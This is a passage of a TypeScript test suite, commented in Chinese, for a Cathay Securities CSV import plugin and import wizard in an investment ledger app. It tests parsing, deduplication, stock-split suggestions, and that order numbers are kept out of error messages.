        const cathayPlugin = plugins.find((p) => p.id === 'cathay_sec_tw_csv');
        expect(cathayPlugin).toBeDefined();
        expect(cathayPlugin?.name).toBe('國泰證券（台股歷史成交明細 CSV）');
      });

      it('getBrokerImportPluginById("cathay_sec_tw_csv") 應回傳有效外掛，且 generateTemplateCsv() 含 UTF-8 BOM 與 15 欄標準表頭', () => {
        const plugin = getBrokerImportPluginById('cathay_sec_tw_csv');
        expect(plugin).toBeDefined();

        const templateCsv = plugin!.generateTemplateCsv();
        expect(templateCsv.startsWith('\uFEFF')).toBe(true);
        expect(templateCsv).toContain(CATHAY_HEADER);

        const parsedRows = parseCsvRows(templateCsv);
        expect(parsedRows.length).toBeGreaterThanOrEqual(2);
        expect(parsedRows[0].join(',')).toBe(CATHAY_HEADER);
      });
    });

    describe('5.2 國泰 15 欄 CSV 解析外掛 (cathaySecTwCsvPlugin)', () => {
      it('應自動掃描前 10 列定位表頭並即刻丟棄前置提示行，回報截斷警告且絕不洩漏前置提示文字至 rows 或 errors', async () => {
        const plugin = await loadCathayPlugin();
        const normalizeName = getNormalizeAssetNameForLookup();

        const promptText =
          '根據您篩選後的結果，總計有 80 筆資料，當前資料為 1-50 筆，如超過上限將僅顯示前50筆';
        const csv = [
          promptText,
          CATHAY_HEADER,
          '範例電子,2026/02/03,100,-10014,現股買,100,10000,14,0,0,0,0,0,A0001,TWD',
          '範例金控,2026/02/04,200,-4020,現股買,20,4000,20,0,0,0,0,0,A0002,TWD',
        ].join('\n');

        const symbolByNameMap = new Map<string, string>([
          [normalizeName('範例電子'), '9901'],
          [normalizeName('範例金控'), '8802'],
        ]);

        const parseResult = plugin.parse(csv, { symbolByNameMap });

        expect(parseResult.errors).toEqual([]);
        expect(Array.isArray(parseResult.warnings)).toBe(true);
        expect(parseResult.warnings!.length).toBeGreaterThan(0);
        expect(parseResult.warnings!.join(' ')).toMatch(/50|截斷|分批|上限|部分/);

        expect(parseResult.rows).toHaveLength(2);
        for (const row of parseResult.rows) {
          expect(row.errors).toEqual([]);
          expect(row.rawRow.join(',')).not.toContain('根據您篩選後的結果');
          expect(row.errors.join(' ')).not.toContain('根據您篩選後的結果');
        }
        expect(parseResult.errors.join(' ')).not.toContain('根據您篩選後的結果');
        expect(parseResult.warnings!.join(' ')).not.toContain('根據您篩選後的結果');
      });

      it('應正確映射買賣別、計算零股成本尾差有效單價並通過 replayLedger 驗算，誤差 > 1 元時阻擋且不洩漏委託書號', async () => {
        const plugin = await loadCathayPlugin();
        const normalizeName = getNormalizeAssetNameForLookup();
        const symbolByNameMap = new Map<string, string>([
          [normalizeName('範例電子'), '9901'],
        ]);

        // 1. 買賣別映射：現股買/零股買/定股買/定期定額買 -> buy (market)；現股賣/零股賣 -> sell
        const mappingCsv = [
          CATHAY_HEADER,
          '範例電子,2026/01/05,100,-10014,現股買,100,10000,14,0,0,0,0,0,MAP001,TWD',
          '範例電子,2026/01/06,33,-1001,零股買,30.3,1000,1,0,0,0,0,0,ORDER98765,TWD',
          '範例電子,2026/01/07,50,-5007,定股買,100,5000,7,0,0,0,0,0,MAP003,TWD',
          '範例電子,2026/01/08,20,-2003,定期定額買,100,2000,3,0,0,0,0,0,MAP004,TWD',
          '範例電子,2026/01/10,100,10953,現股賣,110,11000,15,32,0,0,0,0,MAP005,TWD',
          '範例電子,2026/01/11,10,1095,零股賣,110,1100,1,4,0,0,0,0,MAP006,TWD',
        ].join('\n');

        const parsed = plugin.parse(mappingCsv, { symbolByNameMap });
        expect(parsed.errors).toEqual([]);
        expect(parsed.rows).toHaveLength(6);

        for (let i = 0; i < 4; i += 1) {
          expect(parsed.rows[i].errors).toEqual([]);
          expect(parsed.rows[i].event).toMatchObject({
            type: 'buy',
            tradeKind: 'market',
            symbol: '9901',
          });
        }
        for (let i = 4; i < 6; i += 1) {
          expect(parsed.rows[i].errors).toEqual([]);
          expect(parsed.rows[i].event).toMatchObject({
            type: 'sell',
            symbol: '9901',
          });
        }

        // 2. 零股成本尾差：33 股、成交價 30.3、成本 1000、手續費 1、淨收付 -1001、委託書號 ORDER98765
        const oddLotEvent = parsed.rows[1].event!;
        expect(oddLotEvent.unitPrice as number).toBeCloseTo(1000 / 33, 6);
        expect(String(oddLotEvent.note ?? '')).toContain('30.3');
        expect(String(oddLotEvent.note ?? '')).not.toContain('ORDER98765');

        const testAccount: InvestmentAccount = {
          id: 1,
          name: '國泰測試戶',
          initialCapitalTwd: 50000,
          initialCapitalDate: '2026-01-01',
          createdAt: 1700000000000,
          updatedAt: 1700000000000,
        };
        const ledgerEvent: InvestmentEvent = {
          ...(oddLotEvent as Omit<InvestmentEvent, 'id' | 'accountId' | 'createdAt' | 'updatedAt'>),
          id: 1,
          accountId: 1,
          createdAt: 1700000001000,
          updatedAt: 1700000001000,
        };
        const replay = replayLedger([testAccount], [ledgerEvent]);
        expect(replay.valid).toBe(true);
        const cashDelta = replay.accountStates[1].cashPools.TWD.balance - testAccount.initialCapitalTwd;
        expect(Math.abs(cashDelta - -1001)).toBeLessThan(0.01);

        // 3. 淨收付金額與理論值誤差 > 1 元時必須報錯，且不得包含整列原始資料或明文委託書號
        const mismatchRow1 = '範例電子,2026/02/01,100,-10500,現股買,100,10000,14,0,0,0,0,0,SECRETORD01,TWD';
        const mismatchRow2 = '範例電子,2026/02/02,100,9500,現股賣,100,10000,14,30,0,0,0,0,SECRETORD02,TWD';
        const mismatchParsed = plugin.parse([CATHAY_HEADER, mismatchRow1, mismatchRow2].join('\n'), {
          symbolByNameMap,
        });

        expect(mismatchParsed.rows).toHaveLength(2);
        expect(mismatchParsed.rows[0].errors.length).toBeGreaterThan(0);
        expect(mismatchParsed.rows[0].errors.join(' ')).not.toContain('SECRETORD01');
        expect(mismatchParsed.rows[0].errors.join(' ')).not.toContain(mismatchRow1);

        expect(mismatchParsed.rows[1].errors.length).toBeGreaterThan(0);
        expect(mismatchParsed.rows[1].errors.join(' ')).not.toContain('SECRETORD02');
        expect(mismatchParsed.rows[1].errors.join(' ')).not.toContain(mismatchRow2);
      });

      it('應對不支援買賣別（資買、券賣）回傳列級錯誤，且錯誤訊息不可包含整列原始資料或明文委託書號', async () => {
        const plugin = await loadCathayPlugin();
        const normalizeName = getNormalizeAssetNameForLookup();
        const symbolByNameMap = new Map<string, string>([
          [normalizeName('範例電子'), '9901'],
        ]);

        const marginRow = '範例電子,2026/02/10,1000,-40000,資買,100,100000,142,0,0,60000,0,0,MARGIN999,TWD';
        const shortRow = '範例電子,2026/02/11,1000,89500,券賣,100,100000,142,300,0,0,0,58,SHORT888,TWD';

        const parsed = plugin.parse([CATHAY_HEADER, marginRow, shortRow].join('\n'), {
          symbolByNameMap,
        });

        expect(parsed.rows).toHaveLength(2);
        expect(parsed.rows[0].errors.length).toBeGreaterThan(0);
        expect(parsed.rows[0].errors.join(' ')).not.toContain('MARGIN999');
        expect(parsed.rows[0].errors.join(' ')).not.toContain(marginRow);

        expect(parsed.rows[1].errors.length).toBeGreaterThan(0);
        expect(parsed.rows[1].errors.join(' ')).not.toContain('SHORT888');
        expect(parsed.rows[1].errors.join(' ')).not.toContain(shortRow);
      });

      it('應計算 16 位小寫 hex 之 externalRefHash（同鍵相同、不同委託書號不同），且支援股名正規化與 unresolvedSymbols 去重彙整', async () => {
        const plugin = await loadCathayPlugin();
        const normalizeName = getNormalizeAssetNameForLookup();

        const symbolByNameMap = new Map<string, string>([
          [normalizeName('台積電範例'), '9901'],
          [normalizeName('範例ETF'), '00999'],
        ]);

        const csv = [
          CATHAY_HEADER,
          // 全形空白 + 臺/台異體字 + 空白
          '\u3000臺積電範例 ,2026/03/01,100,-10014,現股買,100,10000,14,0,0,0,0,0,A0001,TWD',
          // 同 date|symbol|orderNo -> 應產生相同 externalRefHash
          '台積電範例,2026/03/01,100,-10014,現股買,100,10000,14,0,0,0,0,0,A0001,TWD',
          // 不同委託書號 A0002 -> 應產生不同 externalRefHash
          '台積電範例,2026/03/01,100,-10014,現股買,100,10000,14,0,0,0,0,0,A0002,TWD',
          // 英文大小寫差異 + 全形空白
          '範例etf\u3000,2026/03/02,200,-4006,現股買,20,4000,6,0,0,0,0,0,B0001,TWD',
          // 未命中股名（兩列空白差異但正規化同值 -> 應去重彙整 rowCount: 2）
          '未知範例股,2026/03/03,50,-2503,現股買,50,2500,3,0,0,0,0,0,U0001,TWD',
          ' 未知範例股\u3000,2026/03/04,50,-2503,現股買,50,2500,3,0,0,0,0,0,U0002,TWD',
        ].join('\n');

        const parsed = plugin.parse(csv, { symbolByNameMap });
        expect(parsed.rows).toHaveLength(6);

        const hash0 = String(parsed.rows[0].event?.externalRefHash ?? '');
        const hash1 = String(parsed.rows[1].event?.externalRefHash ?? '');
        const hash2 = String(parsed.rows[2].event?.externalRefHash ?? '');
        const hash3 = String(parsed.rows[3].event?.externalRefHash ?? '');

        expect(hash0).toMatch(/^[0-9a-f]{16}$/);
        expect(hash1).toBe(hash0);
        expect(hash2).toMatch(/^[0-9a-f]{16}$/);
        expect(hash2).not.toBe(hash0);
        expect(hash3).toMatch(/^[0-9a-f]{16}$/);

        expect(parsed.rows[0].event?.symbol).toBe('9901');
        expect(parsed.rows[3].event?.symbol).toBe('00999');

        expect(String(parsed.rows[0].event?.note ?? '')).not.toContain('A0001');
        expect(String(parsed.rows[2].event?.note ?? '')).not.toContain('A0002');
        expect(String(parsed.rows[3].event?.note ?? '')).not.toContain('B0001');

        // 未命中股名於列標記錯誤且去重彙整至 unresolvedSymbols
        expect(parsed.rows[4].errors.length).toBeGreaterThan(0);
        expect(parsed.rows[5].errors.length).toBeGreaterThan(0);
        expect(parsed.unresolvedSymbols).toEqual([
          {
            rawName: '未知範例股',
            normalizedName: normalizeName('未知範例股'),
            rowCount: 2,
          },
        ]);
      });
    });

    describe('5.3 匯入管線去重、分割 extraEvents 與 symbols 字典同步 (pipeline.ts)', () => {
      it('同日同標的同價量但不同委託書號不互相誤判重複；第二次匯入完全相同 CSV 時 100% 命中重複略過', async () => {
        const normalizeName = getNormalizeAssetNameForLookup();
        const accountId = await addInvestmentAccount(
          {
            name: '國泰管線測試戶',
            initialCapitalTwd: 200000,
            initialCapitalDate: '2026-01-01',
            createdAt: 1700000000000,
            updatedAt: 1700000000000,
          },
          testDb,
        );
        const accounts = await testDb.accounts.toArray();
        const symbolByNameMap = new Map<string, string>([
          [normalizeName('範例電子'), '9901'],
        ]);

        const csv = [
          CATHAY_HEADER,
          '範例電子,2026/04/10,100,-5007,現股買,50,5000,7,0,0,0,0,0,A0001,TWD',
          '範例電子,2026/04/10,100,-5007,現股買,50,5000,7,0,0,0,0,0,A0002,TWD',
        ].join('\n');

        // 第一次預覽：兩筆不同委託書號皆不重複
        const preview1 = await previewBrokerImport({
          pluginId: 'cathay_sec_tw_csv',
          rawData: csv,
          accountId,
          existingAccounts: accounts,
          existingEvents: [],
          symbolByNameMap,
        } as Parameters<typeof previewBrokerImport>[0]);

        expect(preview1.valid).toBe(true);
        expect(preview1.rows).toHaveLength(2);
        expect(preview1.rows[0].isDuplicate).toBe(false);
        expect(preview1.rows[0].included).toBe(true);
        expect(preview1.rows[1].isDuplicate).toBe(false);
        expect(preview1.rows[1].included).toBe(true);
        expect(preview1.eventsToCommit).toHaveLength(2);

        const commit1 = await commitBrokerImport({
          accountId,
          previewResult: preview1,
          dbInstance: testDb,
        });
        expect(commit1.success).toBe(true);
        expect(commit1.importedCount).toBe(2);

        // 第二次匯入完全相同 CSV：100% 命中 isDuplicate: true 並自動略過
        const existingAfterCommit = await getInvestmentEvents(testDb);
        const preview2 = await previewBrokerImport({
          pluginId: 'cathay_sec_tw_csv',
          rawData: csv,
          accountId,
          existingAccounts: accounts,
          existingEvents: existingAfterCommit,
          symbolByNameMap,
        } as Parameters<typeof previewBrokerImport>[0]);

        expect(preview2.rows).toHaveLength(2);
        expect(preview2.rows[0].isDuplicate).toBe(true);
        expect(preview2.rows[0].included).toBe(false);
        expect(preview2.rows[1].isDuplicate).toBe(true);
        expect(preview2.rows[1].included).toBe(false);
        expect(preview2.eventsToCommit).toHaveLength(0);
      });

      it('傳入 extraEvents 分割事件應解除 OVERSOLD_LOT 超賣阻擋，並於 commitBrokerImport 原子寫入事件與 upsert symbols 字典', async () => {
        const normalizeName = getNormalizeAssetNameForLookup();
        const accountId = await addInvestmentAccount(
          {
            name: '國泰分割與字典帳戶',
            initialCapitalTwd: 300000,
            initialCapitalDate: '2025-01-01',
            createdAt: 1700000000000,
            updatedAt: 1700000000000,
          },
          testDb,
        );
        const accounts = await testDb.accounts.toArray();
        const symbolByNameMap = new Map<string, string>([
          [normalizeName('範例科技ETF'), '00999'],
        ]);

        const csv = [
          CATHAY_HEADER,
          '範例科技ETF,2025/02/03,100,-10014,現股買,100,10000,14,0,0,0,0,0,SPLIT001,TWD',
          '範例科技ETF,2026/06/20,400,11947,現股賣,30,12000,17,36,0,0,0,0,SPLIT002,TWD',
        ].join('\n');

        // 未加入分割事件前：賣出 400 股 > 買入 100 股 -> 必觸發 OVERSOLD_LOT
        const withoutSplit = await previewBrokerImport({
          pluginId: 'cathay_sec_tw_csv',
          rawData: csv,
          accountId,
          existingAccounts: accounts,
          existingEvents: [],
          symbolByNameMap,
        } as Parameters<typeof previewBrokerImport>[0]);

        expect(withoutSplit.valid).toBe(false);
        expect(withoutSplit.ledgerIssues.some((issue) => issue.code === 'OVERSOLD_LOT')).toBe(true);

        // 傳入 extraEvents（1 拆 4 分割）與額外 symbolsToUpsert -> 解開超賣並同步寫入
        const withSplit = await previewBrokerImport({
          pluginId: 'cathay_sec_tw_csv',
          rawData: csv,
          accountId,
          existingAccounts: accounts,
          existingEvents: [],
          symbolByNameMap,
          extraEvents: [
            {
              accountId,
              date: '2026-06-11',
              type: 'corporate_action',
              actionKind: 'split',
              symbol: '00999',
              assetName: '範例科技ETF',
              ratioNumerator: 4,
              ratioDenominator: 1,
              currency: 'TWD',
              createdAt: 1700000005000,
              updatedAt: 1700000005000,
            },
          ],
          symbolsToUpsert: [{ symbol: '8802', assetName: '範例金控' }],
        } as Parameters<typeof previewBrokerImport>[0]);

        expect(withSplit.valid).toBe(true);
        expect(withSplit.ledgerIssues).toEqual([]);

        const commitRes = await commitBrokerImport({
          accountId,
          previewResult: withSplit,
          dbInstance: testDb,
        });
        expect(commitRes.success).toBe(true);

        const savedEvents = await getInvestmentEvents(testDb);
        expect(savedEvents).toHaveLength(3);
        const splitEvent = savedEvents.find(
          (e) => e.type === 'corporate_action' && e.actionKind === 'split' && e.symbol === '00999',
        );
        expect(splitEvent).toBeDefined();
        expect(splitEvent?.ratioNumerator).toBe(4);
        expect(splitEvent?.ratioDenominator).toBe(1);

        // 驗證 testDb.symbols 已自動 upsert 匯入事件標的 (00999) 與 symbolsToUpsert (8802)
        const savedSymbols = await testDb.symbols.toArray();
        expect(savedSymbols.some((s) => s.symbol === '00999')).toBe(true);
        const sym8802 = savedSymbols.find((s) => s.symbol === '8802');
        expect(sym8802).toBeDefined();
        expect(sym8802?.assetName).toBe('範例金控');
      });
    });

    describe('5.4 匯入精靈 UI 完整行為測試 (InvestmentImportWizardModal.vue)', () => {
      it('應支援國泰 CSV 警告橫幅、未對應標的補填重算、去識別化分割查詢建議與微調、Issue 篩選、原子寫入及關閉重開狀態清空', async () => {
        marketApi.clearTwSymbolDirectoryCache();

        const dirSpy = vi.spyOn(marketApi, 'fetchTwSymbolDirectory').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          items: [
            {
              symbol: '00999',
              name: '範例科技ETF',
              assetType: 'tw_etf',
              market: 'TWSE',
            },
          ],
          errors: [],
        });

        const splitsSpy = vi.spyOn(marketApi, 'fetchMarketSplits').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          splits: [
            // 早於首次買入 2025-02-03：應自動被過濾不顯示
            {
              symbol: '00999',
              date: '2024-01-10',
              actionKind: 'split',
              ratioNumerator: 2,
              ratioDenominator: 1,
            },
            // 晚於首次買入：應顯示並預設勾選以解開 2026-06-20 賣出 400 股超賣
            {
              symbol: '00999',
              date: '2026-06-11',
              actionKind: 'split',
              ratioNumerator: 4,
              ratioDenominator: 1,
            },
          ],
          errors: [],
        });

        const accountId = await addInvestmentAccount(
          {
            name: '國泰精靈整合帳戶',
            initialCapitalTwd: 500000,
            initialCapitalDate: '2025-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        const accounts = await investmentDb.accounts.toArray();

        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        const fileInput = await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );

        const cathayCsv = [
          '根據您篩選後的結果，總計有 80 筆資料，當前資料為 1-50 筆，如超過上限將僅顯示前50筆',
          CATHAY_HEADER,
          '範例科技ETF,2025/02/03,100,-10014,現股買,100,10000,14,0,0,0,0,0,EX001,TWD',
          '範例未掛牌,2025/03/05,10,-501,零股買,50,500,1,0,0,0,0,0,EX002,TWD',
          '範例科技ETF,2026/06/20,400,11947,現股賣,30,12000,17,36,0,0,0,0,EX003,TWD',
        ].join('\n');

        dispatchFileUpload(fileInput, new File([cathayCsv], 'cathay-trades.csv', { type: 'text/csv' }));
        await flushAsync(140);

        expect(dirSpy).toHaveBeenCalled();

        // 3. 顯示非阻斷警告橫幅
        const warningsBanner = mountRes.container.querySelector('[data-testid="import-warnings-banner"]');
        expect(warningsBanner, '應顯示截斷非阻斷警告橫幅').not.toBeNull();
        expect(warningsBanner!.textContent).toMatch(/50|截斷|分批|上限|部分/);

        // 4. 顯示未對應標的補填區塊並補填 '9901' 後重算，未對應錯誤消失
        const unresolvedInput = mountRes.container.querySelector(
          '[data-testid^="unresolved-symbol-input-"]',
        ) as HTMLInputElement | null;
        expect(unresolvedInput, '未對應標的應顯示補填代號輸入框').not.toBeNull();

        unresolvedInput!.value = '9901';
        unresolvedInput!.dispatchEvent(new Event('input', { bubbles: true }));
        unresolvedInput!.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(40);

        const applyUnresolvedBtn =
          (mountRes.container.querySelector('[data-testid^="unresolved-symbol-apply-"]') as HTMLButtonElement | null) ??
          findButton(mountRes.container, '套用') ??
          findButton(mountRes.container, '重新計算');
        if (applyUnresolvedBtn) {
          applyUnresolvedBtn.click();
        }
        await flushAsync(140);

        expect(
          mountRes.container.querySelector('[data-testid^="unresolved-symbol-input-"]'),
          '補填後未對應輸入區塊或錯誤應消失',
        ).toBeNull();

        // 5. 驗證 fetchMarketSplits 僅傳送去識別化欄位 { symbol, assetType, market }（絕不傳日期或股數）
        expect(splitsSpy).toHaveBeenCalled();
        for (const call of splitsSpy.mock.calls) {
          const arg = call[0] as { symbols?: Array<Record<string, unknown>>; assets?: Array<Record<string, unknown>> };
          const list = [...(arg.symbols ?? []), ...(arg.assets ?? [])];
          expect(list.length).toBeGreaterThan(0);
          for (const item of list) {
            const keys = Object.keys(item);
            expect(keys.every((k) => ['symbol', 'assetType', 'market'].includes(k))).toBe(true);
            expect(item).not.toHaveProperty('date');
            expect(item).not.toHaveProperty('quantity');
          }
        }

        // 分割建議面板僅顯示 2026-06-11，不顯示 2024-01-10，預設勾選並解除超賣使 confirmBtn.disabled === false
        const splitsPanel = mountRes.container.querySelector('[data-testid="split-suggestions-panel"]');
        expect(splitsPanel, '應顯示分割建議面板').not.toBeNull();
        expect(splitsPanel!.textContent).toContain('2026-06-11');
        expect(splitsPanel!.textContent).not.toContain('2024-01-10');

        const confirmBtn =
          findButton(mountRes.container, '確認匯入', '[data-testid="btn-commit-import"]') ??
          findButton(mountRes.container, '開始匯入') ??
          findButton(mountRes.container, '寫入');
        expect(confirmBtn).not.toBeNull();
        expect(confirmBtn!.disabled, '套用建議分割後應解除超賣並允許確認匯入').toBe(false);

        // 6. 取消勾選建議分割 -> 恢復超賣阻擋；再重新勾選並微調分子/分母數值後正常重算
        const splitCheckbox = splitsPanel!.querySelector('input[type="checkbox"]') as HTMLInputElement | null;
        expect(splitCheckbox, '分割建議項目應包含勾選方塊').not.toBeNull();
        expect(splitCheckbox!.checked).toBe(true);

        splitCheckbox!.checked = false;
        splitCheckbox!.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(120);
        expect(confirmBtn!.disabled, '取消勾選建議分割後應恢復超賣阻擋').toBe(true);
        expect(mountRes.container.textContent).toMatch(/超賣|OVERSOLD_LOT/);

        // 重新勾選並調整分子與分母數值（先改為 2/1 仍不足，再改回 4/1 重算成功）
        splitCheckbox!.checked = true;
        splitCheckbox!.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(100);

        const ratioInputs = Array.from(splitsPanel!.querySelectorAll<HTMLInputElement>('input[type="number"]'));
        expect(ratioInputs.length).toBeGreaterThanOrEqual(2);
        const [numInput, denInput] = ratioInputs;

        numInput.value = '2';
        numInput.dispatchEvent(new Event('input', { bubbles: true }));
        numInput.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(100);
        expect(confirmBtn!.disabled, '調降分子為 2 後應不足沖銷 400 股並阻擋').toBe(true);

        numInput.value = '4';
        numInput.dispatchEvent(new Event('input', { bubbles: true }));
        numInput.dispatchEvent(new Event('change', { bubbles: true }));
        denInput.value = '1';
        denInput.dispatchEvent(new Event('input', { bubbles: true }));
        denInput.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(120);
        expect(confirmBtn!.disabled, '調回分子 4 分母 1 後應正常重算並解開超賣').toBe(false);

        // 預覽清單篩選按鈕（僅錯誤與重複 / 全部）
        const filterIssuesBtn = mountRes.container.querySelector(
          '[data-testid="preview-filter-issues"]',
        ) as HTMLButtonElement | null;
        const filterAllBtn = mountRes.container.querySelector(
          '[data-testid="preview-filter-all"]',
        ) as HTMLButtonElement | null;
        expect(filterIssuesBtn, '應提供「僅錯誤與重複」篩選按鈕').not.toBeNull();
        expect(filterAllBtn, '應提供「顯示全部」篩選按鈕').not.toBeNull();

        filterIssuesBtn!.click();
        await flushAsync(50);
        const previewListWhenFiltered = mountRes.container.querySelector('ul.divide-y');
        expect(previewListWhenFiltered?.textContent ?? '').not.toContain('00999');
        expect(previewListWhenFiltered?.textContent ?? '').not.toContain('9901');

        filterAllBtn!.click();
        await flushAsync(50);
        const allRowsAfterFilter = mountRes.container.querySelectorAll('ul.divide-y > li');
        expect(allRowsAfterFilter.length).toBe(3);

        // 7. 確認匯入原子寫入，檢查 events、symbols 與 fileInput 清空
        confirmBtn!.click();
        await flushAsync(140);

        const committedEvents = await getInvestmentEvents(investmentDb);
        expect(committedEvents).toHaveLength(4); // 3 筆 CSV 交易 + 1 筆 2026-06-11 分割
        expect(
          committedEvents.some(
            (e) => e.type === 'corporate_action' && e.actionKind === 'split' && e.symbol === '00999',
          ),
        ).toBe(true);

        const committedSymbols = await investmentDb.symbols.toArray();
        expect(committedSymbols.some((s) => s.symbol === '00999')).toBe(true);
        expect(committedSymbols.some((s) => s.symbol === '9901')).toBe(true);

        expect(fileInput.value).toBe('');

        // 關閉並重新開啟同一精靈實例後，不殘留舊檔名或預覽列
        await mountRes.setOpen(false);
        await mountRes.setOpen(true);

        expect(mountRes.container.textContent).not.toContain('cathay-trades.csv');
        expect(mountRes.container.querySelector('[data-testid="split-suggestions-panel"]')).toBeNull();
        expect(mountRes.container.querySelector('[data-testid="import-warnings-banner"]')).toBeNull();
      });

      it('未寫入直接關閉彈窗時亦應清空檔案輸入與預覽狀態', async () => {
        marketApi.clearTwSymbolDirectoryCache();
        vi.spyOn(marketApi, 'fetchTwSymbolDirectory').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          items: [
            { symbol: '9901', name: '範例電子', assetType: 'tw_stock', market: 'TWSE' },
          ],
          errors: [],
        });
        vi.spyOn(marketApi, 'fetchMarketSplits').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          splits: [],
          errors: [],
        });

        const accountId = await addInvestmentAccount(
          {
            name: '國泰關閉重置帳戶',
            initialCapitalTwd: 200000,
            initialCapitalDate: '2026-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        const accounts = await investmentDb.accounts.toArray();

        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        const fileInput = await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );
        const csv = [
          CATHAY_HEADER,
          '範例電子,2026/02/10,100,-10014,現股買,100,10000,14,0,0,0,0,0,CLOSE01,TWD',
        ].join('\n');
        dispatchFileUpload(fileInput, new File([csv], 'unsaved-close.csv', { type: 'text/csv' }));
        await flushAsync(100);

        expect(mountRes.container.textContent).toContain('unsaved-close.csv');

        // 未寫入直接關閉（觸發關閉按鈕）再重新開啟
        const closeBtn = mountRes.container.querySelector('[data-testid="wizard-close-btn"]') as HTMLButtonElement | null;
        if (closeBtn) {
          closeBtn.click();
          await flushAsync(80);
        } else {
          await mountRes.setOpen(false);
        }
        expect(fileInput.value).toBe('');

        await mountRes.setOpen(true);

        expect(mountRes.container.textContent).not.toContain('unsaved-close.csv');
        expect(await getInvestmentEvents(investmentDb)).toHaveLength(0);
      });

      it('本機資料庫 ±14 天內已存在同標的分割事件時，應於建議面板顯示防重鄰近日期提示，且同日分割事件不會重複新增', async () => {
        marketApi.clearTwSymbolDirectoryCache();
        vi.spyOn(marketApi, 'fetchTwSymbolDirectory').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          items: [
            { symbol: '00999', name: '範例科技ETF', assetType: 'tw_etf', market: 'TWSE' },
          ],
          errors: [],
        });
        vi.spyOn(marketApi, 'fetchMarketSplits').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          splits: [
            {
              symbol: '00999',
              date: '2026-06-11',
              actionKind: 'split',
              ratioNumerator: 4,
              ratioDenominator: 1,
            },
          ],
          errors: [],
        });

        const accountId = await addInvestmentAccount(
          {
            name: '防重分割測試戶',
            initialCapitalTwd: 300000,
            initialCapitalDate: '2025-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        // 預先於本機資料庫建立 2025/02/03 買進 100 股，以及 2026-06-11（同日）與 2026-06-05（±14 天內鄰近）之既有分割情境驗證
        await addInvestmentEvent(
          {
            accountId,
            date: '2025-02-03',
            type: 'buy',
            currency: 'TWD',
            symbol: '00999',
            assetName: '範例科技ETF',
            assetType: 'tw_etf',
            quantity: 100,
            unitPrice: 100,
            fee: 0,
            tax: 0,
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        await addInvestmentEvent(
          {
            accountId,
            date: '2026-06-11',
            type: 'corporate_action',
            actionKind: 'split',
            symbol: '00999',
            assetName: '範例科技ETF',
            ratioNumerator: 4,
            ratioDenominator: 1,
            currency: 'TWD',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );

        const accounts = await investmentDb.accounts.toArray();
        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        const fileInput = await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );

        const csv = [
          CATHAY_HEADER,
          '範例科技ETF,2026/06/20,400,11947,現股賣,30,12000,17,36,0,0,0,0,DUP001,TWD',
        ].join('\n');
        dispatchFileUpload(fileInput, new File([csv], 'dup-split.csv', { type: 'text/csv' }));
        await flushAsync(140);

        const splitsPanel = mountRes.container.querySelector('[data-testid="split-suggestions-panel"]');
        expect(splitsPanel, '±14 天內已有分割紀錄時應顯示建議面板與防重鄰近日期提示').not.toBeNull();
        expect(splitsPanel!.textContent).toMatch(/已存在|鄰近|重複|14/);

        const confirmBtn =
          findButton(mountRes.container, '確認匯入', '[data-testid="btn-commit-import"]') ??
          findButton(mountRes.container, '開始匯入') ??
          findButton(mountRes.container, '寫入');
        expect(confirmBtn).not.toBeNull();
        expect(confirmBtn!.disabled).toBe(false);

        confirmBtn!.click();
        await flushAsync(140);

        // 確認同日分割事件不會重複新增（應仍僅有 1 筆 2026-06-11 分割事件）
        const finalEvents = await getInvestmentEvents(investmentDb);
        const splitEvents = finalEvents.filter(
          (e) => e.type === 'corporate_action' && e.actionKind === 'split' && e.symbol === '00999',
        );
        expect(splitEvents).toHaveLength(1);

        // 驗證僅鄰近不同日（相差 6 天，±14 天內：2026-06-05 既有分割 vs 2026-06-11 建議分割）亦會顯示防重鄰近日期提示
        await investmentDb.events.where('id').equals(splitEvents[0].id!).modify({ date: '2026-06-05' });
        await mountRes.setOpen(false);
        await mountRes.setOpen(true);

        const fileInputNear = await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );
        dispatchFileUpload(fileInputNear, new File([csv], 'near-split.csv', { type: 'text/csv' }));
        await flushAsync(140);

        const nearSplitsPanel = mountRes.container.querySelector('[data-testid="split-suggestions-panel"]');
        expect(nearSplitsPanel, '±14 天內鄰近不同日已有分割紀錄時亦應顯示防重鄰近日期提示').not.toBeNull();
        expect(nearSplitsPanel!.textContent).toMatch(/已存在|鄰近|重複|14/);
      });

      it('多檔未對應標的時先手動補填 0050 即應立即查詢並套用分割解除 OVERSOLD_LOT，且補填其餘標的時保留使用者微調', async () => {
        marketApi.clearTwSymbolDirectoryCache();
        vi.spyOn(marketApi, 'fetchTwSymbolDirectory').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          items: [],
          errors: [],
        });

        const splitsSpy = vi.spyOn(marketApi, 'fetchMarketSplits').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          splits: [
            {
              symbol: '0050',
